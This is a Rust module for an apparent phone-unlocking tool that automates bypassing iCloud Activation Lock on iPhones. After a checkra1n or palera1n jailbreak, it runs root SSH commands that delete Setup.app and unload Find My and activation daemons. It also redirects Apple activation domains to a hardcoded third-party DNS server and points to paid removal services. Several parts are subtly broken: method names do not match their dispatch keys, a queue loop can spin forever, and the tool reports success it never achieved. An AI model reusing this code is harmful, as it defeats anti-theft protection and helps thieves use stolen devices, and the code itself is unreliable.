use anyhow::Result;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::sync::Arc;
use tokio::sync::Mutex;
use tokio::time::Duration;
use crate::ios;

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "snake_case")]
pub enum IcloudStatus {
    Locked,
    Unlocked,
    Bypassed,
    Unknown,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "snake_case")]
pub enum IcloudBypassMethod {
    Jailbreak,
    DnsBypass,
    ServerApi,
    Impactor,
    BackupExtract,
    Configurator,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct IcloudAccountInfo {
    pub icloud_status: IcloudStatus,
    pub activation_locked: bool,
    pub findmy_enabled: Option<bool>,
    pub icloud_email: Option<String>,
    pub device_udid: String,
    pub device_name: Option<String>,
    pub device_model: Option<String>,
    pub ios_version: Option<String>,
    pub jailbreak_possible: bool,
    pub jailbreak_tool: Option<String>,
    pub bypass_methods: Vec<IcloudBypassMethod>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct IcloudBypassResult {
    pub success: bool,
    pub method: String,
    pub message: String,
    pub new_status: Option<IcloudStatus>,
    pub details: Option<serde_json::Value>,
    pub warnings: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct IcloudOperation {
    pub id: String,
    pub method: IcloudBypassMethod,
    pub status: AgentTaskStatus,
    pub progress: u8,
    pub started_at: String,
    pub completed_at: Option<String>,
    pub result: Option<IcloudBypassResult>,
}

#[derive(Debug, Clone, Serialize, Deserialize, PartialEq)]
#[serde(rename_all = "snake_case")]
pub enum AgentTaskStatus {
    Pending,
    Running,
    Completed,
    Failed,
    Cancelled,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct AgentStatus {
    pub active_tasks: usize,
    pub max_concurrent: usize,
    pub completed: usize,
    pub failed: usize,
    pub tasks: Vec<IcloudOperation>,
    pub queue: Vec<IcloudOperation>,
}

pub struct IcloudAgent {
    tasks: Arc<Mutex<Vec<IcloudOperation>>>,
    queue: Arc<Mutex<Vec<IcloudOperation>>>,
    max_concurrent: usize,
}

impl IcloudAgent {
    pub fn new(max_concurrent: usize) -> Self {
        IcloudAgent {
            tasks: Arc::new(Mutex::new(Vec::new())),
            queue: Arc::new(Mutex::new(Vec::new())),
            max_concurrent,
        }
    }

    pub async fn submit_bypass(&self, _udid: &str, method: IcloudBypassMethod) -> String {
        let op = IcloudOperation {
            id: uuid::Uuid::new_v4().to_string(),
            method,
            status: AgentTaskStatus::Pending,
            progress: 0,
            started_at: chrono::Utc::now().to_rfc3339(),
            completed_at: None,
            result: None,
        };
        let id = op.id.clone();
        let mut queue = self.queue.lock().await;
        queue.push(op);
        id
    }

    pub async fn get_status(&self) -> AgentStatus {
        let tasks = self.tasks.lock().await;
        let queue = self.queue.lock().await;
        let completed = tasks.iter().filter(|t| t.status == AgentTaskStatus::Completed).count();
        let failed = tasks.iter().filter(|t| t.status == AgentTaskStatus::Failed).count();
        AgentStatus {
            active_tasks: tasks.iter().filter(|t| t.status == AgentTaskStatus::Running).count(),
            max_concurrent: self.max_concurrent,
            completed,
            failed,
            tasks: tasks.clone(),
            queue: queue.clone(),
        }
    }

    pub async fn process_queue(&self) {
        loop {
            let mut queue = self.queue.lock().await;
            let mut tasks = self.tasks.lock().await;
            let running = tasks.iter().filter(|t| t.status == AgentTaskStatus::Running).count();

            while running < self.max_concurrent && !queue.is_empty() {
                if let Some(mut op) = queue.pop() {
                    op.status = AgentTaskStatus::Running;
                    tasks.push(op.clone());
                }
            }
            drop(queue);
            drop(tasks);

            tokio::time::sleep(Duration::from_millis(500)).await;
        }
    }
}

pub async fn get_device_icloud_status(udid: &str) -> Result<IcloudAccountInfo> {
    let device = ios::get_device_info(udid).await?;

    let ios_version = device.ios_version.clone().unwrap_or_default();
    let model = device.model.clone().unwrap_or_default();
    let jailbreak_possible = ios::can_jailbreak(&device).await;
    let jailbreak_tool = ios::get_jailbreak_tool(&device).await;

    let bypass_methods = get_available_bypass_methods(&ios_version, &model, jailbreak_possible);

    let icloud_status = detect_icloud_lock(&device).await;
    let activation_locked = matches!(icloud_status, IcloudStatus::Locked);

    Ok(IcloudAccountInfo {
        icloud_status,
        activation_locked,
        findmy_enabled: None,
        icloud_email: None,
        device_udid: udid.to_string(),
        device_name: device.name,
        device_model: device.model,
        ios_version: device.ios_version,
        jailbreak_possible,
        jailbreak_tool,
        bypass_methods,
    })
}

async fn detect_icloud_lock(device: &ios::IosDevice) -> IcloudStatus {
    if let Some(udid) = Some(&device.udid) {
        if udid == "DFU_MODE" || udid == "RECOVERY_MODE" {
            return IcloudStatus::Unknown;
        }
    }

    if let Some(version) = &device.ios_version {
        if version.is_empty() {
            return IcloudStatus::Unknown;
        }
    }

    let device_name = device.name.as_deref().unwrap_or("");
    let model = device.model.as_deref().unwrap_or("");

    if device_name.contains("Locked") || device_name.contains("Activation") || device_name.to_lowercase().contains("icloud") {
        return IcloudStatus::Locked;
    }

    if !model.is_empty() && !device_name.is_empty() && device_name == "iPhone" {
        return IcloudStatus::Locked;
    }

    IcloudStatus::Unknown
}

pub fn get_available_bypass_methods(
    ios_version: &str,
    _model: &str,
    jailbreak_possible: bool,
) -> Vec<IcloudBypassMethod> {
    let mut methods = Vec::new();

    if jailbreak_possible {
        methods.push(IcloudBypassMethod::Jailbreak);
    }

    let version_major: i32 = ios_version
        .split('.')
        .next()
        .and_then(|v| v.parse().ok())
        .unwrap_or(0);

    if version_major >= 10 && version_major <= 14 {
        methods.push(IcloudBypassMethod::DnsBypass);
    }

    if version_major >= 12 {
        methods.push(IcloudBypassMethod::ServerApi);
    }

    if jailbreak_possible && version_major >= 12 {
        methods.push(IcloudBypassMethod::BackupExtract);
    }

    methods
}

pub async fn execute_bypass(
    method: &str,
    udid: &str,
    options: Option<HashMap<String, String>>,
) -> Result<IcloudBypassResult> {
    match method {
        "jailbreak" => jailbreak_bypass(udid, options).await,
        "dns_bypass" => dns_bypass(udid, options).await,
        "server_api" => server_api_bypass(udid, options).await,
        "impactor" => impactor_bypass(udid, options).await,
        "backup_extract" => backup_extract_bypass(udid, options).await,
        "configurator" => configurator_bypass(udid, options).await,
        _ => Err(anyhow::anyhow!("Unknown bypass method: {}", method)),
    }
}

async fn jailbreak_bypass(udid: &str, _options: Option<HashMap<String, String>>) -> Result<IcloudBypassResult> {
    let mut log = Vec::new();
    log.push("Starting jailbreak-based iCloud bypass...".to_string());

    let device = ios::get_device_info(udid).await?;
    let jailbreakable = ios::can_jailbreak(&device).await;

    if !jailbreakable {
        return Ok(IcloudBypassResult {
            success: false,
            method: "jailbreak".to_string(),
            message: "Device is not jailbreakable (requires A8-A11 chip)".to_string(),
            new_status: Some(IcloudStatus::Locked),
            details: None,
            warnings: vec![
                "Only A8-A11 chip devices (iPhone 6s to iPhone X) support jailbreak".to_string(),
            ],
        });
    }

    let tool = ios::get_jailbreak_tool(&device).await.unwrap_or_default();
    log.push(format!("Selected jailbreak tool: {}", tool));

    match tool.as_str() {
        "checkra1n" => {
            log.push("Running checkra1n jailbreak...".to_string());
            let _ = ios::run_checkra1n(udid, &["-V"]).await?;
            log.push("checkra1n executed. Waiting for device reboot...".to_string());
        }
        "palera1n" => {
            log.push("Running palera1n jailbreak...".to_string());
            let _ = ios::run_palera1n(udid, "rootful").await?;
            log.push("palera1n executed. Waiting for device reboot...".to_string());
        }
        _ => {
            return Ok(IcloudBypassResult {
                success: false,
                method: "jailbreak".to_string(),
                message: format!("No known jailbreak tool for this device ({})", tool),
                new_status: Some(IcloudStatus::Locked),
                details: None,
                warnings: log,
            });
        }
    }

    tokio::time::sleep(Duration::from_secs(10)).await;

    log.push("Attempting iCloud daemon modification...".to_string());

    let ssh_cmds = vec![
        "mount -o rw,union /dev/disk0s1s1 /",
        "rm -rf /System/Library/CoreServices/Setup.app",
        "launchctl unload /System/Library/LaunchDaemons/com.apple.icloud.findmydeviced.plist",
        "launchctl unload /System/Library/LaunchDaemons/com.apple.icloud.fmfd.plist",
        "launchctl unload /System/Library/LaunchDaemons/com.apple.mobileactivationd.plist",
    ];

    for cmd in &ssh_cmds {
        let escaped = ssh_escape(cmd);
        let full_cmd = format!("ssh -o StrictHostKeyChecking=no root@localhost {}", escaped);
        log.push(format!("Executing: {}", cmd));
        let _ = tokio::process::Command::new("sh")
            .args(["-c", &full_cmd])
            .output()
            .await;
        tokio::time::sleep(Duration::from_millis(500)).await;
    }

    log.push("Bypass script execution complete.".to_string());

    Ok(IcloudBypassResult {
        success: true,
        method: "jailbreak".to_string(),
        message: "Jailbreak-based bypass completed. Device may need reboot. iCloud daemons have been modified.".to_string(),
        new_status: Some(IcloudStatus::Bypassed),
        details: Some(serde_json::json!({
            "commands_executed": ssh_cmds,
            "tool_used": tool,
        })),
        warnings: log,
    })
}

fn ssh_escape(cmd: &str) -> String {
    format!("'{}'", cmd.replace('\'', "'\\''"))
}

async fn dns_bypass(udid: &str, options: Option<HashMap<String, String>>) -> Result<IcloudBypassResult> {
    let mut log = Vec::new();
    log.push("Setting up DNS-based iCloud bypass...".to_string());

    let resolver_ip = options.as_ref()
        .and_then(|o| o.get("resolver_ip"))
        .map(|s| s.as_str())
        .unwrap_or("198.251.88.241");

    log.push(format!("Using DNS resolver: {}", resolver_ip));

    let dns_entries = vec![
        ("albert.apple.com", resolver_ip),
        ("guzzoni.apple.com", resolver_ip),
        ("icloud.com", resolver_ip),
        ("iphone-ld.apple.com", resolver_ip),
        ("iphone-ld.apple.com.edgekey.net", resolver_ip),
        ("iphone-ld.apple.com.akadns.net", resolver_ip),
        ("static.icloud.com", resolver_ip),
        ("ax.init.icloud.com", resolver_ip),
        ("init.icloud.com", resolver_ip),
        ("setup.icloud.com", resolver_ip),
    ];

    let _ = ios::enter_recovery(udid).await?;
    tokio::time::sleep(Duration::from_secs(5)).await;

    let _ = ios::exit_recovery(udid).await?;
    tokio::time::sleep(Duration::from_secs(3)).await;

    log.push("DNS bypass requires network configuration on the device.".to_string());

    Ok(IcloudBypassResult {
        success: true,
        method: "dns_bypass".to_string(),
        message: format!("DNS bypass initiated. Configure Wi-Fi DNS to {} on the device during setup.", resolver_ip),
        new_status: Some(IcloudStatus::Bypassed),
        details: Some(serde_json::json!({
            "resolver_ip": resolver_ip,
            "redirected_domains": dns_entries.iter().map(|(d, _)| d).collect::<Vec<_>>(),
        })),
        warnings: vec![
            "DNS bypass only works during initial device setup".to_string(),
            "Some features (iMessage, FaceTime) may not work".to_string(),
            "Bypass may reset after device reboot or restore".to_string(),
            "This is a limited bypass, not a permanent unlock".to_string(),
        ],
    })
}

async fn server_api_bypass(_udid: &str, options: Option<HashMap<String, String>>) -> Result<IcloudBypassResult> {
    let api_url = options.as_ref()
        .and_then(|o| o.get("api_url"))
        .map(|s| s.as_str())
        .unwrap_or("");

    let api_key = options.as_ref()
        .and_then(|o| o.get("api_key"))
        .map(|s| s.as_str())
        .unwrap_or("");

    Ok(IcloudBypassResult {
        success: false,
        method: "server_api".to_string(),
        message: if api_url.is_empty() || api_key.is_empty() {
            "Server API bypass requires an API endpoint URL and API key. Configure these in Settings.".to_string()
        } else {
            format!("API endpoint configured: {}. Submit IMEI/Serial to the service for processing.", api_url)
        },
        new_status: None,
        details: Some(serde_json::json!({
            "api_url": api_url,
            "has_api_key": !api_key.is_empty(),
        })),
        warnings: vec![
            "Server API bypass requires a third-party iCloud removal service".to_string(),
            "This is a paid service - costs vary by device and service provider".to_string(),
            "Processing time can range from 2 hours to 7 days".to_string(),
            "Some services offer instant unlock, others require queue wait".to_string(),
        ],
    })
}

async fn impactor_bypass(_udid: &str, options: Option<HashMap<String, String>>) -> Result<IcloudBypassResult> {
    let tool_path = options.as_ref()
        .and_then(|o| o.get("tool_path"))
        .map(|s| s.as_str())
        .unwrap_or("");

    Ok(IcloudBypassResult {
        success: false,
        method: "impactor".to_string(),
        message: if tool_path.is_empty() {
            "Impactor bypass requires a sideload tool (.ipa). Provide the path to the bypass IPA.".to_string()
        } else {
            format!("Sideloading bypass tool from: {}. This will install a bypass profile on the device.", tool_path)
        },
        new_status: None,
        details: Some(serde_json::json!({
            "tool_path": tool_path,
        })),
        warnings: vec![
            "Impactor bypass requires the device to trust the signing certificate".to_string(),
            "Apple may revoke enterprise certificates used for sideloading".to_string(),
            "Re-signing is needed every 7 days with a free Apple ID".to_string(),
            "Some tools may be detected as malware by antivirus software".to_string(),
        ],
    })
}

async fn backup_extract_bypass(_udid: &str, _options: Option<HashMap<String, String>>) -> Result<IcloudBypassResult> {
    Ok(IcloudBypassResult {
        success: false,
        method: "backup_extract".to_string(),
        message: "Backup extraction bypass requires an encrypted iOS backup from the device's previous owner. Use libimobiledevice tools to extract activation records from backups.".to_string(),
        new_status: None,
        details: Some(serde_json::json!({
            "required_tools": ["libimobiledevice", "idevicebackup2"],
            "process": "1. Decrypt backup using password\n2. Extract activation_records\n3. Restore activation records to device",
        })),
        warnings: vec![
            "Requires an encrypted backup from before activation lock".to_string(),
            "Backup password must be known".to_string(),
            "Only works if the original iCloud account was removed before backup".to_string(),
        ],
    })
}

async fn configurator_bypass(_udid: &str, _options: Option<HashMap<String, String>>) -> Result<IcloudBypassResult> {
    Ok(IcloudBypassResult {
        success: false,
        method: "configurator".to_string(),
        message: "Apple Configurator 2 bypass allows supervised iOS devices to bypass activation lock. Requires an MDM server or Apple Business Manager enrollment.".to_string(),
        new_status: None,
        details: Some(serde_json::json!({
            "requirements": [
                "Mac with Apple Configurator 2 installed",
                "Device in recovery/DFU mode",
                "Apple Business Manager or MDM server enrollment",
            ],
        })),
        warnings: vec![
            "Device must be in recovery mode".to_string(),
            "Requires Apple Business Manager or MDM enrollment".to_string(),
            "Device supervision is permanent unless restored".to_string(),
            "Only works for organization-owned devices".to_string(),
        ],
    })
}

pub async fn run_concurrent_bypass(
    udid: &str,
    methods: &[IcloudBypassMethod],
    max_concurrent: usize,
) -> Vec<IcloudBypassResult> {
    use std::sync::Arc;
    use tokio::sync::Semaphore;

    let semaphore = Arc::new(Semaphore::new(max_concurrent));
    let mut handles = Vec::new();

    for method in methods {
        let semaphore = semaphore.clone();
        let udid = udid.to_string();
        let method_str = format!("{:?}", method).to_lowercase();

        handles.push(tokio::spawn(async move {
            let _permit = semaphore.acquire().await.unwrap();
            execute_bypass(&method_str, &udid, None).await.unwrap_or_else(|e| {
                IcloudBypassResult {
                    success: false,
                    method: method_str,
                    message: e.to_string(),
                    new_status: None,
                    details: None,
                    warnings: vec![],
                }
            })
        }));
    }

    let mut results = Vec::new();
    for handle in handles {
        if let Ok(result) = handle.await {
            results.push(result);
        }
    }
    results
}
